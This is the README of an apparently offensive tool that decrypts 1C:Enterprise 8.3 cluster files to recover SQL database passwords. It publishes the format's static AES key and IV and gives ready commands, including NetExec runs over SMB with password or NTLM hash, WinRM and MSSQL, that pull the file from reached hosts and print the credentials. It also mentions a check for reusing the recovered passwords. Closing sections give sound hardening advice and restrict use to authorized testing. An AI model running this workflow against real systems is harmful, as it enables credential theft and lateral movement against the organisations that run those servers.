# onec-dumper

```
     ██████╗ ███╗   ██╗███████╗ ██████╗
    ██╔═══██╗████╗  ██║██╔════╝██╔════╝
    ██║   ██║██╔██╗ ██║█████╗  ██║
    ██║   ██║██║╚██╗██║██╔══╝  ██║
    ╚██████╔╝██║ ╚████║███████╗╚██████╗
     ╚═════╝ ╚═╝  ╚═══╝╚══════╝ ╚═════╝
               d u m p e r
```

Recover the DBMS account password of every infobase from a **1C:Enterprise 8.3** cluster
file (`1CV8Clst.lst`). Ships as a standalone Python script and as a **NetExec (nxc)**
module, so the file can be pulled and decrypted straight from a host you already reached.

Nothing is brute-forced and no dictionary is involved. 1C stores the database password in
a *reversible* form, so anyone who can read the file can recover it offline.

```
$ python3 onec_dumper.py 1CV8Clst.lst

Infobase                    DB user   Password            Ciphertext
Demo_Accounting             sa        Demo-Pa55w0rd       FpLGfohxF3<SNIP>XXArP1Fow=
Demo_Trade                  sa        An0ther-Demo!       mBNo8Rh5cE<SNIP>jdG2Q8ABQ=
```

---

## Why this works

The 1C:Enterprise 8.3 cluster keeps its configuration in `1CV8Clst.lst`. For every
infobase that is registered with an explicit SQL account, the password is stored next to
the connection string, encrypted like this:

```
password field (base64)  ->  AES-128-CBC  ->  <infobase id>,"<password>"
```

The AES key and IV are **constants of the file format**, identical in every 8.3 cluster,
not a per-installation secret:

```
KEY = 7D5A39D625A10A476FAD6AB519C4E092
IV  = 6D4A7FD2C4A791B48E4296A6B3CF765D
```

That is the whole weakness: the ciphertext travels and sits in backups, on shares and on
the 1C server itself, and decrypting it needs nothing but those two constants. A hash
would at least have forced an offline crack, this does not.

Only entries that carry a database account have a password in the file. When the
infobase uses Windows authentication the username and password fields are empty and
there is nothing to recover. Other base64 values elsewhere in the file are cluster
service and session keys, not credentials. This tool reports only the account entries,
on purpose, so its output never claims more than it can prove.

---

## Install

```bash
git clone https://github.com/cleverg0d/ONEC.git
cd ONEC
pip install pycryptodomex    # or pycryptodome, both are supported
```

---

## Standalone usage

```bash
# table with the account, password and the ciphertext as it is written in the file
python3 onec_dumper.py /path/to/1CV8Clst.lst

# same, plus the base64 -> bytes -> hex -> plaintext steps, useful for a report
python3 onec_dumper.py /path/to/1CV8Clst.lst --verbose

# machine readable
python3 onec_dumper.py /path/to/1CV8Clst.lst --json

# mask the passwords, for a public screenshot or a demo
python3 onec_dumper.py /path/to/1CV8Clst.lst --redact

# colour is auto: on for a terminal, off when piped; override with --color=always|never
python3 onec_dumper.py /path/to/1CV8Clst.lst --color=always

# verify the key handling without any file
python3 onec_dumper.py --self-test
```

A synthetic cluster file is included so you can try it immediately:

```bash
python3 examples/build_example.py examples/1CV8Clst.lst
python3 onec_dumper.py examples/1CV8Clst.lst -v
```

Both screenshots are real runs against the bundled synthetic file, so they carry no customer
data. Full credentials, what a normal run gives you:

![full output](docs/output-full.png)

`--redact` masks the passwords and `-v` adds the decryption walkthrough - the pair to put into a
report or a public post:

![redacted output](docs/output-redacted.png)

Typical locations of the cluster file on a Windows 1C server:

```
C:\Program Files\1cv8\srvinfo\reg_1541\1CV8Clst.lst
C:\Program Files (x86)\1cv8\srvinfo\reg_1541\1CV8Clst.lst
C:\ProgramData\1C\1CE\srvinfo\reg_1541\1CV8Clst.lst
```

Find it from a shell on the host:

```cmd
dir /s /b C:\*1CV8Clst.lst
```

---

## NetExec module

Copy `nxc/1c_cluster.py` into `~/.nxc/modules/` and it shows up as `1c_cluster` for `smb`,
`winrm` and `mssql`. It probes the eight standard install locations for `1CV8Clst.lst` on its
own, so in the normal case you only give it a host and credentials.

The module never needs the password it is looking for. Pick whichever position you
already hold:

**SMB** - any account that can read the file: a local admin on the 1C server (`C$`), or an
account with read rights on the share that stores it.

```bash
nxc smb 10.0.0.10 -u user -p 'password' -M 1c_cluster
nxc smb 10.0.0.10 -u user -H <ntlm hash> -M 1c_cluster
nxc smb 10.0.0.10 -u user -p 'password' -M 1c_cluster -o SHARE=BACKUP PATH='1C\1CV8Clst.lst'
nxc smb 10.0.0.10 -u user -p 'password' -M 1c_cluster -o PATH='C:\Program Files\1cv8\srvinfo\reg_1541\1CV8Clst.lst'
```

**WinRM** - any account allowed to open a shell and read the file. It is read as base64 through
PowerShell, so no share or admin right on `C$` is needed, and a codepage never breaks the parse.
With `-o SEARCH=true` the module walks `Program Files`, `Program Files (x86)` and `ProgramData`
when the standard paths miss, which covers renamed and non-default 1C installations.

```bash
nxc winrm 10.0.0.10 -u user -p 'password' -M 1c_cluster
nxc winrm 10.0.0.10 -u user -p 'password' -M 1c_cluster -o SEARCH=true
```

**MSSQL** - any `sysadmin` login on the host. The file is read with `OPENROWSET(BULK)`,
so `xp_cmdshell` stays off and nothing is written to the target.

```bash
nxc mssql 10.0.0.10 -u sa -p 'password' --local-auth -M 1c_cluster

# masked output for a screenshot, with generic infobase names
nxc mssql 10.0.0.10 -u sa -p 'password' --local-auth -M 1c_cluster -o REDACT=true LABEL=true
```

Results come out as an aligned table: infobase, DB user, password, ciphertext. Passwords are
printed highlighted, so a run you actually use gives you the credential; add `-o REDACT=true`
when the output goes into a screenshot, and `-o LABEL=true` to keep the customer's infobase
names out of it. Ciphertexts are abbreviated to
`head<SNIP>tail`. Output keeps the mapping infobase -> account -> password, prints the static
key used, and finishes with a ready reuse check, because DB accounts found this way are very often reused
on the same or another SQL server:

```
1C_CLUSTER  [*] 1c_cluster: cluster file found: C:\Program Files\1cv8\srvinfo\reg_1541\1CV8Clst.lst (10822 bytes)
1C_CLUSTER  [+] 1c_cluster: recovered 18 credential entries
1C_CLUSTER  [*] 1c_cluster: AES-128-CBC, static 1C 8.3 key 7D5A39D625A10A476FAD6AB519C4E092
1C_CLUSTER  [*] 1c_cluster: IV 6D4A7FD2C4A791B48E4296A6B3CF765D - recovered, not cracked
  infobase    user password   ciphertext
  --------------------------------------
  INFOBASE_01 sa   {h******** hY2Jux/k<SNIP>SOoWzQxF
```

A real run against a lab host with `-o REDACT=true LABEL=true`, which is the combination for a
publishable screenshot. The table is printed as fixed-width plain text, not through a renderer,
so it keeps its columns in any terminal and never reflows:

![module output](docs/output-nxc.png)

Options

| Option | Applies to | Meaning |
| --- | --- | --- |
| `PATH` | smb, winrm, mssql | Explicit path to the file instead of probing the default locations |
| `SHARE` | smb | Read from this share instead of `C$` (for example a backup share) |
| `REDACT` | smb, winrm, mssql | `true` masks the passwords in the output, for public screenshots |
| `TOKENS` | smb, winrm, mssql | `false` drops the ciphertext column, for a narrower table |
| `LABEL` | smb, winrm, mssql | `true` prints `INFOBASE_01..NN` instead of real names, so a run can be published |
| `SEARCH` | smb, winrm | walk the install roots when the standard paths miss (winrm uses `Get-ChildItem`) |

---

## How it stays version independent

The layout of `1CV8Clst.lst` differs between 8.2, 8.3.x and 8.3.14+, and fields have been
added over the years. A field-position parser breaks on those changes, so the module takes
the other route: it scans the raw file for base64 tokens, tries to decrypt each one, and
keeps the results whose plaintext really looks like `<id>,"<password>"`. Layout changes do
not affect the result.

The standalone script does parse records, because it also has to report the infobase name
and the DB user exactly as written in the file, but it keys off the record markers rather
than fixed offsets.

---

## Defensive notes

- The password of a SQL account is not a secret on a machine where the cluster file can be
  read. Treat `1CV8Clst.lst` as a credential store: restrict ACLs on `srvinfo`, keep file
  backups of the 1C server under the same protection as AD backups, and monitor read
  access to it.
- Every database of a cluster usually shares one SQL account, so a single leaked file
  exposes all of them. Use a dedicated account per infobase with the minimum rights
  instead of `sa`.
- The recovered SQL account is normally `sysadmin`, which means `xp_cmdshell` and code
  execution as the SQL service account. Hiding the file is not enough if the account
  itself is over-privileged.
- The static key/IV is a property of the format, published in 1C documentation and known
  tooling. It cannot be rotated. Protection has to come from access control, not from
  the cipher.

---

## Legal

For authorized security testing, CTF work and your own infrastructure only. Reading
someone else's credential store without written permission is a crime in most
jurisdictions. You are responsible for how you use this.

## License

MIT, see [LICENSE](LICENSE).

---

Author: **cleverg0d** - [github.com/cleverg0d](https://github.com/cleverg0d)
